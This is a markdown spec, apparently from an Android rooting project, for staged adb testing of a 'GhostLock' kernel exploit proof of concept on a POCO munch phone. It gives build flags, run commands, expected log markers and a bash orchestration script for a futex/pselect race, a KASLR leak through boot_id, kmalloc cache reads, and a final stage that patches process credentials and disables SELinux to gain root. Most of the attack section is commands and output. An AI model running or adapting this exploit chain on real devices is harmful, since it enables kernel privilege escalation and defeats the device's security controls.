# Staged adb test kit — munch GhostLock PoC (READ-ONLY spec)

> **Status: SPEC ONLY — no local adb / no binary yet. Build in Codespace, test on-device later.**
> This stages the *future* munch PoC ( `tools/munch_port/offset.h` + `ghostlock/src/targets/munch/target.h` )
> so every step is fail-closed on fingerprint mismatch and the full write is last.
> Existing root path (`pc-tool/run.bat` → fastboot injection → KernelSU Jailbreak) stays intact; see `pc-tool/README.md`.
> Feasibility arithmetic remains `docs/PORTING-F4.md` (waiter_word=15, res_out vehicle). This kit **measures** reality on-device.
> **⚠️ SLIDE placeholder note:** `ghostlock/src/targets/munch/target.h:133-138` `SLIDE_NFULNL_LOGGER_OFF 0x31a3e70` etc are **T878U placeholders, NOT munch values** (`tools/munch_port/offset.h:159-163` `#warning`). Any run with current placeholders is **leak-only / no-write validation only** (S0–S2). Do not treat S1 `slide-kaslr-ok` with placeholders as a real KASLR base — derive real anchors per `docs/SLIDE-DERIVATION-PLAN.md` (Codespace, ≤10 workers) and `ghostlock/README.md` before S3. S3 is **last, destructive, may panic** — RAM-only (reboot, not brick), back up data, reboot cleanly between runs; see `ghostlock/README.md` leak-only + RAM-bound gates (`APP_MAX_DIRECT_RAM_OFFSET` / `APP_IS_PLAUSIBLE_MM_BASE`, child `write()` before `_exit()`).

## 0. Payloads layout (extends `pc-tool/README.md §Payloads`)

```
pc-tool/
  README.md               # [0]..[7] chain; payloads/ksud+magica late-load
  run.bat                 # one-click fastboot tool
  payloads/
    .gitkeep              # today: empty
    ksud                  # (existing doc) populated after kernelsu.ko build
    magica                # (existing doc) populated after kernelsu.ko build
    munch-dry             # S0 — word-overlap no-write (NDK PIE, --dry)
    munch-slide           # S1 — leak-only boot_id oracle (fork+pipe, no write)
    munch-ks-probe        # S2 — kmalloc-2k 1-D kmalloc_caches dump (read-only)
    munch-full            # S3 — full route LAST (CFI → pipe physrw → cred)
    README.md             # (created with kit) explains staged order
```

*Why `pc-tool/payloads/`?* `pc-tool/rootmypoco.py` already auto-pushes `payloads/ksud`+`payloads/magica` to `/data/local/tmp` if present. The staged GhostLock binaries reuse that convention (`/data/local/tmp/munch-*`, `chmod 755`) so `run.bat` never needs to change — tester just `adb push`s the stage they want. Future `pc-tool/payloads/README.md` will document the order `dry → slide → ks-probe → full`.

## 1. Build (Codespace — produces all 4 PIEs)

```sh
# in Codespace, from repo root (.android-ndk-r29 via .devcontainer/setup-ndk-r29.sh; API 31 matches ghostlock/Makefile API ?=31)
NDK=/opt/android-ndk-r29  # or $ANDROID_NDK_ROOT/.android-ndk-r29; API 31 (matches ghostlock/Makefile API ?=31, NDK r29 linux-x86_64)
# 1) capture expected fingerprint from YOUR device first (do not guess)
adb shell getprop ro.build.fingerprint | tr -d '\r'
# e.g. POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys
# 2) build each stage with baked fingerprint (fail-closed at runtime)
FP="POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys"  # replace with your adb output
make -C ghostlock PROJECT=munch API=31 EXTRA_CFLAGS="-DBUILD_FINGERPRINT=\"\\\"$FP\\\"\"" preload
# outputs: ghostlock/build/munch/bin/preload.so + embedded su_daemon
# stage exes are the same core with different --mode flags; strip & copy:
# (also builds ghostlock/build/munch/bin/munch PIE via `make -C ghostlock munch API=31 EXTRA_CFLAGS="-DBUILD_FINGERPRINT=\"\\\"$FP\\\"\""` — see ghostlock/Makefile: API ?=31; workflow build-munch-poc.yml uses the literal form EXTRA_CFLAGS="-DBUILD_FINGERPRINT=\"POCO/...\"")
aarch64-linux-android31-clang -fPIE -pie -O2 -Isrc -Ighostlock/src -include ghostlock/src/targets/munch/target.h \
  -DBUILD_FINGERPRINT="\"$FP\"" ghostlock/src/standalone.c ghostlock/src/main.c ghostlock/src/slide.c ghostlock/src/fops.c ghostlock/src/pipe.c ghostlock/src/root.c ghostlock/src/util.c -o /tmp/munch-dry -pthread
# repeat with -DSTAGE_DRY / STAGE_SLIDE etc. or single binary with argv[1] dispatch; then:
cp /tmp/munch-dry pc-tool/payloads/munch-dry
cp /tmp/munch-slide pc-tool/payloads/munch-slide  # same build, --slide-only
cp /tmp/munch-ks-probe pc-tool/payloads/munch-ks-probe  # --ks-probe
cp /tmp/munch-full pc-tool/payloads/munch-full    # no flag = full
sha256sum pc-tool/payloads/munch-*
# vermagic check for kernelsu.ko path (unchanged):
modinfo kernelsu/kernelsu.ko | grep vermagic  # 4.19.157-perf-g1f9b135a6fcc SMP preempt mod_unload aarch64
```

> `tools/munch_port/offset.h:BUILD_FINGERPRINT` defaults to `"unknown"` — host tool *must* inject the real `getprop` value at compile time. Runtime `log_startup_context()` prints `label=munch_... fingerprint=...` on every stage.

## 2. Host preflight (run before any stage)

```sh
adb shell getprop ro.build.fingerprint | tr -d '\r'           # record & compare to BUILD_FINGERPRINT (must == POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys)
adb shell getprop ro.product.model | tr -d '\r'               # expect 22021211RG
adb shell getprop ro.build.version.incremental | tr -d '\r'   # expect V816.0.12.0.ULMMIXM
adb shell uname -r | tr -d '\r'                               # expect 4.19.157-perf-g1f9b135a6fcc
adb shell getenforce | tr -d '\r'; adb shell cat /proc/self/attr/current | tr -d '\r'
adb shell ls -l /data/local/tmp | tr -d '\r'
adb shell cat /proc/sys/kernel/random/boot_id | tr -d '\r'   # sanity: readable for S1 (ce1e9825-...)
# optional bundle verify (no device needed):
# sha256sum -c pc-tool/payloads/SHA256SUMS && echo "SHA256 OK"
# for f in pc-tool/payloads/munch-*; do file "$f" | grep -q "aarch64.*pie executable" && echo "$f aarch64 PIE OK" || echo "$f BAD"; done
```

If fingerprint ≠ baked `BUILD_FINGERPRINT`, **every stage must abort with no kernel write** (see fail-closed below). Do not bypass with `setenforce` or `--force`.

---

## 3. The 4 stages (strict order, stop on first non-success)

### S0 — `dry` — word-overlap no-write

**What it proves:** pselect6 overlay lands where we think (waiter base word 15 on shipped `4.19.157-perf-g1f9b135a6fcc`; see `tools/munch_port/offset.h` measured geometry) **without any kernel write**. Paints `fd_set`s with known canaries, triggers the futex `FUTEX_WAIT_REQUEUE_PI` race, and the consumer thread (`sched_setattr_tid`) fires only to time the `pselect` entry — then checks via `slide_pselect_*` helpers that `waiter_word` and `fake_lock/task/prio` offsets (words 21/22/23 = res_out[1/2/3]) are within the controlled `fd_set` words. No `configfs_write_once`, no `kernel_write_data`.

| item | spec |
|------|------|
| **binary** | `pc-tool/payloads/munch-dry` (PIE, `BUILD_FINGERPRINT` baked) |
| **adb push+run** | `adb push pc-tool/payloads/munch-dry /data/local/tmp/munch-dry && adb shell chmod 755 /data/local/tmp/munch-dry && adb shell /data/local/tmp/munch-dry --dry 2>&1 \| tee munch-dry.log` <br>Alt (direct pipe): `adb shell "chmod 755 /data/local/tmp/munch-dry; /data/local/tmp/munch-dry --dry"` |
| **success marker** (grep) | `dry-ok.*waiter_word=15` **and** `overlap-ok.*words=21,22,23.*res_out` <br>Full line: `pr_success("dry-ok waiter_word=%d shift=%d words=%d,%d,%d res_out=1,2,3 pselect_nfds=%d\n", ...)` <br>**Also expect:** `startup context` + `build config label=munch_22021211RG_ULMMIXM` at top. Absence of any `cfi write` / `kernel_write` log confirms no-write. |
| **fail-closed (fingerprint)** | On entry: `if (strcmp(getprop_fingerprint, BUILD_FINGERPRINT)!=0) { pr_error("fingerprint-mismatch expected=%s got=%s aborting no-write\n", BUILD_FINGERPRINT, got); exit 2; }` <br>**Marker:** `fingerprint-mismatch.*aborting no-write` + `exit 2` — zero syscalls to `futex`/`pselect` beyond startup. Host must capture fingerprint *before* running: `adb shell getprop ro.build.fingerprint` and rebuild if mismatch. |
| **other fail** | `dry-fail.*waiter_word=15.*overlap-miss` or `dry-fail.*pselect.*timeout` etc. → stop, attach `munch-dry.log` to `docs/PORTING-F4.md`. Do NOT proceed to S1. |
| **docs/PORTING-F4.md log line** | `- [ ] S0 dry (YYYY-MM-DD): fingerprint=<ro.build.fingerprint> munch-dry dry-ok waiter_word=15 overlap=21,22,23/res_out NFDS=320 shift=15 log=munch-dry.log` <br>On fail: `dry-fail reason=<overlap-miss|fingerprint-mismatch|timeout> waiter_word=15 ...` |
| **host verify** | `grep -q "dry-ok" munch-dry.log && echo PASS || echo FAIL` <br>`grep -q "fingerprint-mismatch" munch-dry.log && echo FAIL-CLOSED` |

### S1 — `slide` — leak-only `boot_id` oracle

**What it proves:** KASLR slide can be derived on this firmware via the `boot_id` data alias **without any kernel write**. Forks a child, runs the `slide_*` futex race (`FUTEX_WAIT_REQUEUE_PI` → `FUTEX_CMP_REQUEUE_PI` → `slide_pselect_stack_copy`) to place a forged waiter that aliases `nfulnl_logger` / `random.boot_id` data, then `slide_read_stext()` reads `/proc/sys/kernel/random/boot_id` as hex, reconstructs the 16-byte value, checks `(leaked>>48)==0xffff`, subtracts `p0_alias_image_offset(SLIDE_NFULNL_LOGGER)` to yield `stext`. Parent collects `stext` over a pipe. Up to `SLIDE_MAX_ATTEMPTS=20`. No `configfs_write`, no cred patch.

| item | spec |
|------|------|
| **binary** | `pc-tool/payloads/munch-slide` (same core, `--slide-only` or `--leak-only`) |
| **adb push+run** | `adb push pc-tool/payloads/munch-slide /data/local/tmp/munch-slide && adb shell chmod 755 /data/local/tmp/munch-slide && adb shell /data/local/tmp/munch-slide --slide-only 2>&1 \| tee munch-slide.log` <br>For verbose child logs: `adb shell /data/local/tmp/munch-slide --slide-only --verbose 2>&1 \| tee munch-slide.log` |
| **success marker** | `slide boot_id-derived_stext` **and** `slide-kaslr-ok.*base=0xffffff[0-9a-f]+ slide=0x[0-9a-f]+` <br>Exact strings from `ghostlock/src/slide.c`: <br>`slide boot_id_leaked_nfulnl_logger pid=%d value=0x... stext=0x...` <br>`slide boot_id-derived_stext pid=%d value=0x...` <br>`slide-kaslr-ok pid=%d base=0x... slide=0x...` <br>**Base must satisfy:** `base & 0xfff == 0` and `base >= 0xffffff8008080000` (`KIMAGE_TEXT_BASE` for munch VA39). |
| **fail-closed** | Identical fingerprint gate as S0: `fingerprint-mismatch expected=... got=... aborting no-write` → exit 2, **no fork/pipe/futex race started**. Also fail if `/proc/sys/kernel/random/boot_id` unreadable: `slide boot_id read denied errno=%d` → log as `slide-fail boot_id-denied`, still no write. |
| **other fail** | `slide attempt %d failed n=%zd status=%d` ×20 → `slide-fail kaslr-leak-failed` <br>`slide bad leaked pointer=0x...` → alias math wrong (check `P0_PHYS_OFFSET`/`P0_KERNEL_PHYS_LOAD` from `tools/munch_port/offset.h`). |
| **docs/PORTING-F4.md log line** | `- [ ] S1 slide (YYYY-MM-DD): fingerprint=<fp> munch-slide slide-kaslr-ok base=0xffffff8008xxxxxx slide=0x00xxxxxx boot_id=0x... log=munch-slide.log` <br>On fail: `slide-fail reason=<fingerprint-mismatch|boot_id-denied|bad-pointer|timeout(20)> attempts=20` |
| **host verify** | `grep -q "slide-kaslr-ok" munch-slide.log && grep -q "boot_id-derived_stext" munch-slide.log && echo PASS` <br>Cross-check: `adb shell grep -m1 munch /proc/kallsyms` should start with the leaked `base` (if readable; non-root kallsyms may be restricted — log anyway). |

### S2 — `ks-probe` — `kmalloc-2k` 1-D `kmalloc_caches` dump (read-only)

**What it proves:** `KMALLOC_CACHES_OFF=0x26846b8` and the `kmalloc-2k` bucket (index 11, cgroup/normal) are correct on the **running** kernel, and the pipe `struct pipe_buffer` reclaim will land on a slab backed by that cache — all via **reads only**. After establishing the KASLR slide (reuses S1 leak or re-derives), it: (1) `kernel_read_data(fd, kmalloc_caches, cache_slots, sizeof(cache_slots))` over the 1-D array (`KMALLOC_CACHE_SLOTS = KMALLOC_CACHE_TYPES(4) * KMALLOC_BUCKETS`); (2) extracts `kmalloc_normal_1k/2k`, `kmalloc_cgroup_1k/2k` (bucket 10/11); (3) runs `pipe_reclaim_cache_gate(fd)` which walks `pipebuf_page_base + off` → `direct_to_head_page` → `slab_cache` pointer and `page_type`, comparing to `cache_slots[slot]` to find `pipe_cache_slot_hit`. No `kernel_write_data`, no `configfs_write_once`, no `pipe_phys_write`.

| item | spec |
|------|------|
| **binary** | `pc-tool/payloads/munch-ks-probe` (`--ks-probe` or `--kmalloc-probe`) |
| **adb push+run** | `adb push pc-tool/payloads/munch-ks-probe /data/local/tmp/munch-ks-probe && adb shell chmod 755 /data/local/tmp/munch-ks-probe && adb shell /data/local/tmp/munch-ks-probe --ks-probe 2>&1 \| tee munch-ks-probe.log` <br>Optional: `adb shell /data/local/tmp/munch-ks-probe --ks-probe --kmalloc-index=11 --dump-all 2>&1 \| tee munch-ks-probe.log` |
| **success marker** | `ks-probe-ok` **and** `kmalloc.*2k.*0xffffff` **and** `pipe_cache_gate-ok` <br>Concrete: <br>`kmalloc_normal_2k_cache=0xffffff...` <br>`kmalloc_cgroup_2k_cache=0xffffff...` <br>`candidate_slab_cache=0x...` <br>`pipe_cache_gate_ok=1` + `pipe_cache_page_index=[0..7]` + `pipe_cache_slot_hit=[0..KMALLOC_CACHE_SLOTS)` <br>From `ghostlock/src/pipe.c:pipe_reclaim_cache_gate()`: `pipe_cache_matches(slab_cache)` true for `KMALLOC_PIPE_INDEX==11` (0x800). <br>**1-D check:** `KMALLOC_CACHE_SLOT(CGROUP,11)` and `KMALLOC_CACHE_SLOT(NORMAL,11)` printed; no 2-D heuristics. |
| **fail-closed** | Fingerprint gate first: `fingerprint-mismatch ... aborting no-read` → exit 2, no `open_ashmem_device` / no `kernel_read_data`. If `kmalloc_caches` reads as zeros: `ks-probe-fail kmalloc_caches-zero` → indicates `KMALLOC_CACHES_OFF` wrong for this fingerprint — stop, do not proceed to S3. |
| **other fail** | `ks-probe-fail gate-miss slot_hit=-1 slab=0x... type=0x...` (pipe pages not on expected kmalloc-2k cache — check `P0_PAGE_OFFSET`/`VMEMMAP_START`). <br>`ks-probe-fail read-error errno=%d` (ashmem/configfs read denied). |
| **docs/PORTING-F4.md log line** | `- [ ] S2 ks-probe (YYYY-MM-DD): fingerprint=<fp> munch-ks-probe ks-probe-ok kmalloc_cgroup_2k=0xffffff... kmalloc_normal_2k=0xffffff... gate_ok=1 page_idx=0..7 slot_hit=<n>/52 vmemmap=0xffffffbffc... log=munch-ks-probe.log` <br>On fail: `ks-probe-fail reason=<fingerprint-mismatch|kmalloc-zero|gate-miss|read-error> slot_hit=-1 ...` |
| **host verify** | `grep -q "ks-probe-ok" munch-ks-probe.log && grep -q "pipe_cache_gate_ok=1\|pipe_cache_gate_ok" munch-ks-probe.log && echo PASS` <br>Dump: `grep -E "kmalloc.*2k|slab_cache|slot_hit|page_type" munch-ks-probe.log` |

### S3 — `full` — full GhostLock route (LAST, destructive)

**What it proves:** End-to-end `pselect` → CFI → `kmalloc-2k` pipe physrw → `cred`/`selinux` write **only after S0-S2 all PASS**. Runs `run_main_route_threads()` (waiter+owner+consumer) → `do_pselect_fake_lock_route()` → `try_cfi_stage()` (writes `binwrite_target` via `configfs_write_once`, repairs `noop_llseek`, verifies via `configfs_read_once`, then `restore_slide_boot_id`, `leak_kernel_base`, `install_child_root` loop over `PIPE_MAX_ATTEMPTS=12` → `install_pipe_physrw` + `install_android_root` patching `cred` uid/gid/caps/sid). May panic/reboot — run last, with explicit user confirmation, and capture `dmesg`.

| item | spec |
|------|------|
| **binary** | `pc-tool/payloads/munch-full` (no flag; full `run_exploit()`) |
| **adb push+run** | `adb push pc-tool/payloads/munch-full /data/local/tmp/munch-full && adb shell chmod 755 /data/local/tmp/munch-full && adb shell 'getprop ro.build.fingerprint; uname -r; /data/local/tmp/munch-full 2>&1' \| tee munch-full.log` <br>Seatbelt wrapper (recommended): `adb shell 'echo 3 > /proc/sys/kernel/printk; /data/local/tmp/munch-full; echo exit:$?'` then `adb shell dmesg \| tail -n 200 > dmesg-munch-full.log` |
| **success marker** | `pipe physrw` summary with `root` **and** `write_ok` <br>From `ghostlock/src/main.c:run_exploit()`: <br>`pipe-physrw-summary pid=%d done=1 root=1 kaslr=1 base=0x... slide=0x...` <br>`pipe physrw pid=%d done=1 root=1 kaslr=1 read_ok=1 write_ok=1 rw64=1/1 uid=...->0 sid=...->... selinux=... setgid=0 setuid=0 setenforce=0/...` <br>Followed by `id` check: `adb shell su -c id` or `adb shell /data/local/tmp/munch-full --check` → `uid=0(root)` . |
| **fail-closed** | Fingerprint gate **before any kernel page prep**: `fingerprint-mismatch expected=... got=... aborting no-write` → exit 2. Also: `cfi_last_step` diagnostics on fail (see `ghostlock/src/fops.c:try_cfi_stage()` steps 0-11, 30-34). Any `cfi-fail step=<n> errno=<e>` without `dirty` flag means no persistent write; if `dirty=1`, the `fail:` path already attempted restore of `ashmem_misc_fops` and `fake_fops` null owner. |
| **other fail** | `cfi write ret=... errno=...` → `cfi-fail step=1` <br>`cfi read ret=...` → `step=3` <br>`pipe physrw read_ok=0 write_ok=0` → `step=8` / `pipe_stage_attempts=12` <br>**No success?** Iterate `PSELECT_ENTER_DELAY_USEC` (fops.c `route_delay_usec`) and `pipe_cache` drains, or conclude infeasible for this fingerprint — document as such, do not retry blindly. |
| **docs/PORTING-F4.md log line** | `- [ ] S3 full (YYYY-MM-DD): fingerprint=<fp> munch-full <pipe-physrw-summary|fops-before|physrw_read_ok=0/1 physrw_write_ok=0/1 cfi_step=<n> cfi_errno=<e> kaslr_base=0x... pipe_attempts=<n>> log=munch-full.log dmesg=dmesg-munch-full.log` <br>On success: `- [x] S3 full (YYYY-MM-DD): fingerprint=<fp> munch-full PASS uid 0->0 cred_sid ... selinux 1->0 kaslr_base=0x...` |
| **host verify** | `grep -q "pipe physrw.*done=1.*root=1" munch-full.log && grep -q "write_ok=1" munch-full.log && echo PASS \|\| echo FAIL` <br>`adb shell su -c "id; getenforce; ls -l /data/adb/modules"` <br>**Restore:** `adb shell su -c setenforce 1` after success. On panic, `adb wait-for-device; adb shell dmesg` . |

## 4. Orchestration template (copy-paste)

```sh
#!/usr/bin/env bash
# staged-munch.sh — run from host (bash), stop on first non-PASS
set -e
FP=$(adb shell getprop ro.build.fingerprint | tr -d '\r')
echo "fingerprint=$FP baked=POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys"
if [ "$FP" != "POCO/munch_global/munch:14/UKQ1.231207.002/V816.0.12.0.ULMMIXM:user/release-keys" ]; then
  echo "FINGERPRINT MISMATCH — rebuild PIEs with FP=\"$FP\" per docs/STAGED-ADB-TEST-KIT.md §1, then re-preflight"
  exit 2
fi
for stage in dry slide ks-probe full; do
  bin="pc-tool/payloads/munch-$stage"
  remote="/data/local/tmp/munch-$stage"
  log="munch-$stage.log"
  flag="--$stage"; [ "$stage" = "full" ] && flag=""
  [ "$stage" = "dry" ] && flag="--dry"
  [ "$stage" = "slide" ] && flag="--slide-only"
  [ "$stage" = "ks-probe" ] && flag="--ks-probe"
  echo "=== S: $stage flag=$flag ==="
  adb push "$bin" "$remote"
  adb shell chmod 755 "$remote"
  if [ "$stage" = "full" ]; then
    echo "FULL is destructive. Type YES to continue:"; read ans; [ "$ans" = "YES" ] || exit 0
  fi
  adb shell "$remote $flag" 2>&1 | tee "$log"
  case "$stage" in
    dry) grep -q "fingerprint-mismatch" "$log" && echo "FAIL-CLOSED exit 2 — rebake FP" && exit 2
         grep -q "dry-ok" "$log" || { echo "S0 dry FAIL — see $log"; exit 1; } ;;
    slide) grep -q "slide-kaslr-ok" "$log" || { echo "S1 slide FAIL — see $log"; exit 1; } ;;
    ks-probe) grep -q "ks-probe-ok" "$log" || { echo "S2 ks-probe FAIL — see $log"; exit 1; } ;;
    full) grep -q "pipe physrw.*write_ok=1" "$log" && echo "S3 PASS — root achieved" || echo "S3 FAIL — see $log dmesg" ;;
  esac
done
```

## 5. `pc-tool/payloads/README.md` to create (one paragraph)

> Staged GhostLock test kit for munch — run in order. `munch-dry` (S0) checks pselect word 15 overlap without kernel writes; `munch-slide` (S1) leaks KASLR via `boot_id` only; `munch-ks-probe` (S2) dumps the 1-D `kmalloc_caches` 2k bucket and pipe cache gate (reads only); `munch-full` (S3) runs the full route last and may panic. Every stage aborts with `fingerprint-mismatch ... aborting no-write` if `getprop ro.build.fingerprint` ≠ baked `BUILD_FINGERPRINT`. Copy `docs/STAGED-ADB-TEST-KIT.md` markers into `docs/PORTING-F4.md` after each run.

## 6. How to credit `docs/PORTING-F4.md`

Append under `## Status` or new `## Staged test kit results`:

```md
- [ ] S0 dry — fingerprint POCO/munch_global/munch:... munch-dry dry-ok waiter_word=15 overlap=21,22,23/NFDS=320 log=munch-dry.log (YYYY-MM-DD, tester)
- [ ] S1 slide — fingerprint ... munch-slide slide-kaslr-ok base=0xffffff8008080000 slide=0x... boot_id=... (YYYY-MM-DD)
- [ ] S2 ks-probe — fingerprint ... munch-ks-probe ks-probe-ok cgroup_2k=0x... normal_2k=0x... gate_ok=1 slot=... (YYYY-MM-DD)
- [ ] S3 full — fingerprint ... munch-full PASS|FAIL physrw_read_ok=1 write_ok=1 cfi_step=0 kaslr_base=0x... (YYYY-MM-DD)
```

---

*References:* `pc-tool/README.md` (fastboot injection chain + payloads/ksud convention), `docs/PORTING-F4.md` (feasibility verdict, frame arithmetic SP0-0x198/SP0-0x210, nf_nat/boot_id oracles), `tools/munch_port/offset.h` (KIMAGE 0xffffff8008080000, PSELECT_WAITER_WORD_SHIFT 15, KMALLOC_CACHES_OFF 0x26846b8, PIPE_OBJECT_SIZE 0x800), `ghostlock/src/common.h` (KMALLOC_CACHE_SLOTS, KMALLOC_PIPE_INDEX 11), `ghostlock/src/slide.c` (`slide_leak_kernel_base`, `slide_read_stext`), `ghostlock/src/pipe.c` (`pipe_reclaim_cache_gate`), `ghostlock/src/fops.c` (`try_cfi_stage` steps, `PSELECT_CFI_ROUTE_ATTEMPTS`).

